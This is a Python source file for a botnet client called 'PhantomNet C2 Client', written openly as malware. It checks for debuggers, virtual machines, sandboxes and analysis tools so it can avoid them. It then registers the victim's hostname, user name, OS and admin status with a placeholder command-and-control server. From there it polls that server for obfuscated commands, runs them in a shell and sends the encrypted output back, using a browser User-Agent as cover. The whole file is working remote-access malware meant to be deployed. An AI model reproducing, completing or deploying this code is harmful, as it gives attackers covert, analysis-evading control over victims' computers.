#!/usr/bin/env python3
"""
PhantomNet C2 Client - Streamlined Edition
Advanced C2 client with stealth capabilities
"""

import os
import random
import string
import time
import json
import base64
import socket
import struct
import hashlib
import platform
import subprocess
import requests
import threading
import sys
from datetime import datetime
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad, unpad
from Crypto.Random import get_random_bytes
from Crypto.Hash import SHA256

# Configuration - Update these values
SERVER_URL = "https://your-c2-server.com:8443"  # Update with your server URL
BOT_ID = "PHANTOM_" + ''.join(random.choices(string.digits, k=6))
SESSION_TOKEN = ""
ENCRYPTION_KEY = ""
MASTER_KEY = b'phantom_master_key_2024'

# Anti-analysis variables
DEBUGGER_PRESENT = False
VIRTUAL_MACHINE = False
SANDBOX_DETECTED = False

class PhantomEvasion:
    def __init__(self):
        self.blacklisted_processes = [
            "wireshark.exe", "fiddler.exe", "procmon.exe", "processhacker.exe",
            "ollydbg.exe", "x64dbg.exe", "ida64.exe", "ida.exe", "ghidra.exe",
            "windbg.exe", "immunity.exe", "radare2.exe", "gdb.exe",
            "wireshark", "fiddler", "procmon", "processhacker"
        ]
        self.blacklisted_windows = [
            "Wireshark", "Fiddler", "Process Monitor", "Process Hacker",
            "x64dbg", "IDA Pro", "Ghidra", "WinDbg", "Immunity Debugger"
        ]

    def detect_debugger(self):
        global DEBUGGER_PRESENT
        if self.is_debugger_present():
            DEBUGGER_PRESENT = True
            return True
        return False

    def detect_virtual_machine(self):
        global VIRTUAL_MACHINE
        vm_indicators = ["VMware", "VBox", "Virtual", "QEMU", "Xen", "VirtualBox"]
        
        # Check system info
        system_info = platform.system() + " " + platform.release()
        for indicator in vm_indicators:
            if indicator.lower() in system_info.lower():
                VIRTUAL_MACHINE = True
                return True
        
        # Check for VM-specific files
        vm_files = [
            "/sys/class/dmi/id/product_name",
            "/proc/scsi/scsi",
            "/proc/ide/hda/driver"
        ]
        
        for vm_file in vm_files:
            if os.path.exists(vm_file):
                try:
                    with open(vm_file, 'r') as f:
                        content = f.read().lower()
                        for indicator in vm_indicators:
                            if indicator.lower() in content:
                                VIRTUAL_MACHINE = True
                                return True
                except:
                    pass
        
        return False

    def detect_sandbox(self):
        global SANDBOX_DETECTED
        sandbox_processes = ["sandboxie.exe", "cuckoo.exe", "anubis.exe", "joebox.exe"]
        for process in sandbox_processes:
            if self.process_exists(process):
                SANDBOX_DETECTED = True
                return True
        return False

    def check_blacklisted_processes(self):
        for process in self.blacklisted_processes:
            if self.process_exists(process):
                return True
        return False

    def sleep_evasion(self):
        # Random sleep to avoid detection
        time.sleep(random.uniform(2, 8))

    def is_debugger_present(self):
        try:
            import ctypes
            return ctypes.windll.kernel32.IsDebuggerPresent()
        except:
            return False

    def process_exists(self, process_name):
        try:
            if platform.system() == "Windows":
                output = subprocess.check_output(['tasklist'], universal_newlines=True, stderr=subprocess.DEVNULL)
            else:
                output = subprocess.check_output(['ps', 'aux'], universal_newlines=True, stderr=subprocess.DEVNULL)
            return process_name.lower() in output.lower()
        except:
            return False

class PhantomCrypto:
    def __init__(self, encryption_key):
        self.key = encryption_key

    def encrypt(self, data):
        if isinstance(data, str):
            data = data.encode()
        
        iv = get_random_bytes(16)
        cipher = AES.new(self.key, AES.MODE_GCM, nonce=iv)
        ciphertext, tag = cipher.encrypt_and_digest(pad(data, AES.block_size))
        return base64.b64encode(iv + tag + ciphertext).decode()

    def decrypt(self, encrypted_data):
        try:
            encrypted_data = base64.b64decode(encrypted_data)
            iv = encrypted_data[:16]
            tag = encrypted_data[16:32]
            ciphertext = encrypted_data[32:]
            cipher = AES.new(self.key, AES.MODE_GCM, nonce=iv)
            return unpad(cipher.decrypt_and_verify(ciphertext, tag), AES.block_size).decode()
        except Exception as e:
            return None

    def obfuscate_command(self, command):
        xor_key = random.randint(1, 255)
        obfuscated = ''.join(chr(ord(c) ^ xor_key) for c in command)
        obfuscated = obfuscated[::-1]
        obfuscated = chr(xor_key) + obfuscated
        return obfuscated

    def deobfuscate_command(self, obfuscated):
        try:
            xor_key = ord(obfuscated[0])
            obfuscated = obfuscated[1:]
            obfuscated = obfuscated[::-1]
            deobfuscated = ''.join(chr(ord(c) ^ xor_key) for c in obfuscated)
            return deobfuscated
        except:
            return obfuscated

class SystemInfo:
    @staticmethod
    def get_hostname():
        return socket.gethostname()

    @staticmethod
    def get_username():
        return os.getenv('USERNAME') or os.getenv('USER') or 'Unknown'

    @staticmethod
    def get_os_version():
        return platform.system() + " " + platform.release()

    @staticmethod
    def get_capabilities():
        capabilities = []
        
        # Check for admin privileges
        try:
            if platform.system() == "Windows":
                import ctypes
                is_admin = ctypes.windll.shell32.IsUserAnAdmin()
            else:
                is_admin = os.geteuid() == 0
            
            if is_admin:
                capabilities.append("admin")
        except:
            pass
        
        capabilities.extend(["network", "filesystem", "process_control"])
        return capabilities

class CommandExecutor:
    def __init__(self, encryption_key):
        self.crypto = PhantomCrypto(encryption_key)

    def execute_command(self, command, args):
        try:
            if platform.system() == "Windows":
                full_command = command + " " + " ".join(args) if args else command
                result = subprocess.run(full_command, shell=True, capture_output=True, text=True, timeout=30)
            else:
                full_command = [command] + args if args else [command]
                result = subprocess.run(full_command, capture_output=True, text=True, timeout=30)
            
            output = result.stdout + result.stderr
            return output if output else "Command executed successfully"
        except subprocess.TimeoutExpired:
            return "Command timed out"
        except Exception as e:
            return f"Error executing command: {str(e)}"

    def execute_shell_command(self, command):
        return self.execute_command("cmd.exe" if platform.system() == "Windows" else "/bin/bash", 
                                  ["/c", command] if platform.system() == "Windows" else ["-c", command])

    def execute_powershell_command(self, command):
        if platform.system() == "Windows":
            return self.execute_command("powershell.exe", ["-Command", command])
        else:
            return "PowerShell not available on this system"

class PhantomNetwork:
    def __init__(self, encryption_key):
        self.crypto = PhantomCrypto(encryption_key)
        self.session = requests.Session()
        self.session.headers.update({
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36"
        })

    def send_request(self, endpoint, data):
        try:
            url = SERVER_URL + endpoint
            headers = {
                "Content-Type": "application/json",
                "Accept": "application/json",
                "X-Requested-With": "XMLHttpRequest"
            }
            
            # Encrypt data if encryption key is available
            if self.crypto.key:
                encrypted_data = self.crypto.encrypt(json.dumps(data))
                payload = {"encrypted_data": encrypted_data}
            else:
                payload = data
            
            response = self.session.post(url, json=payload, headers=headers, timeout=30)
            
            if response.status_code == 200:
                response_data = response.json()
                if "encrypted_data" in response_data and self.crypto.key:
                    decrypted_data = self.crypto.decrypt(response_data["encrypted_data"])
                    return json.loads(decrypted_data) if decrypted_data else response_data
                return response_data
            else:
                return None
        except Exception as e:
            return None

    def register_bot(self):
        global SESSION_TOKEN, ENCRYPTION_KEY
        
        bot_info = {
            "hostname": SystemInfo.get_hostname(),
            "os": SystemInfo.get_os_version(),
            "username": SystemInfo.get_username(),
            "capabilities": SystemInfo.get_capabilities()
        }
        
        request_data = {
            "bot_id": BOT_ID,
            "bot_info": bot_info
        }
        
        response = self.send_request("/register", request_data)
        if response and "session_token" in response:
            SESSION_TOKEN = response["session_token"]
            ENCRYPTION_KEY = response["encryption_key"]
            return True
        return False

    def get_commands(self):
        if not SESSION_TOKEN:
            return {}
        
        request_data = {
            "session_token": SESSION_TOKEN
        }
        
        response = self.send_request("/heartbeat", request_data)
        if response and "commands" in response:
            return response["commands"]
        return []

    def send_result(self, command_id, result, status):
        if not SESSION_TOKEN:
            return False
        
        request_data = {
            "session_token": SESSION_TOKEN,
            "command_id": command_id,
            "result": result,
            "status": status
        }
        
        response = self.send_request("/result", request_data)
        return bool(response)

class PhantomBot:
    def __init__(self):
        self.evasion = PhantomEvasion()
        self.network = PhantomNetwork(MASTER_KEY)
        self.executor = CommandExecutor(MASTER_KEY)
        self.encryption_key = MASTER_KEY
        self.running = False

    def initialize(self):
        # Perform evasion checks
        if (self.evasion.detect_debugger() or
            self.evasion.detect_virtual_machine() or
            self.evasion.detect_sandbox() or
            self.evasion.check_blacklisted_processes()):
            return False
        
        # Sleep evasion
        self.evasion.sleep_evasion()
        
        # Register with C2 server
        return self.network.register_bot()

    def run(self):
        self.running = True
        
        while self.running:
            try:
                # Get commands from server
                commands = self.network.get_commands()
                
                for command_data in commands:
                    try:
                        # Deobfuscate command
                        command = self.executor.crypto.deobfuscate_command(command_data["command"])
                        args = [self.executor.crypto.deobfuscate_command(arg) for arg in command_data.get("args", [])]
                        
                        # Execute command
                        result = self.executor.execute_command(command, args)
                        
                        # Send result back
                        self.network.send_result(command_data["id"], result, "completed")
                        
                    except Exception as e:
                        # Send error result
                        self.network.send_result(command_data["id"], f"Error: {str(e)}", "failed")
                
                # Sleep before next check
                time.sleep(random.uniform(5, 15))
                
            except Exception as e:
                # If there's an error, wait longer before retrying
                time.sleep(30)

    def stop(self):
        self.running = False

def main():
    """Main entry point"""
    bot = PhantomBot()
    
    if bot.initialize():
        print(f"Bot {BOT_ID} initialized successfully")
        bot.run()
    else:
        print("Failed to initialize bot")

if __name__ == "__main__":
    main()
